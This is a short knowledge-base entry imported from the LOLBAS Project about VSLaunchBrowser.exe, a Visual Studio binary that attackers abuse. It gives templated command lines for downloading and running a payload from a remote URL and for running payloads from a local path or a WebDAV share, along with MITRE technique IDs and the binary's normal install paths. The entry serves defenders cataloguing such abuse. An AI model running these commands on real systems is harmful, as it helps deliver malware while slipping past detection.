---
title: "VSLaunchBrowser.exe (LOLBin)"
type: tool
status: imported
tags: [lolbas, lolbin, download, execute]
---
# VSLaunchBrowser.exe

Microsoft Visual Studio browser launcher tool for web applications debugging

## How attackers use it
- **Download** (T1105): Download and execute payload from remote server
  `VSLaunchBrowser.exe .exe {REMOTEURL:.exe}`
- **Execute** (T1127): Execute payload via VSLaunchBrowser as parent process
  `VSLaunchBrowser.exe .exe {PATH_ABSOLUTE:.exe}`
- **Execute** (T1127): Execute payload from WebDAV server via VSLaunchBrowser as parent process
  `VSLaunchBrowser.exe .exe {PATH_SMB}`

## Normal locations
- `C:\Program Files\Microsoft Visual Studio\<version>\Community\Common7\IDE\VSLaunchBrowser.exe`
- `C:\Program Files (x86)\Microsoft Visual Studio\<version>\Community\Common7\IDE\VSLaunchBrowser.exe`

Related: [[lolbins]]

_Source: LOLBAS Project (https://lolbas-project.github.io), GPL-3.0. Imported automatically._
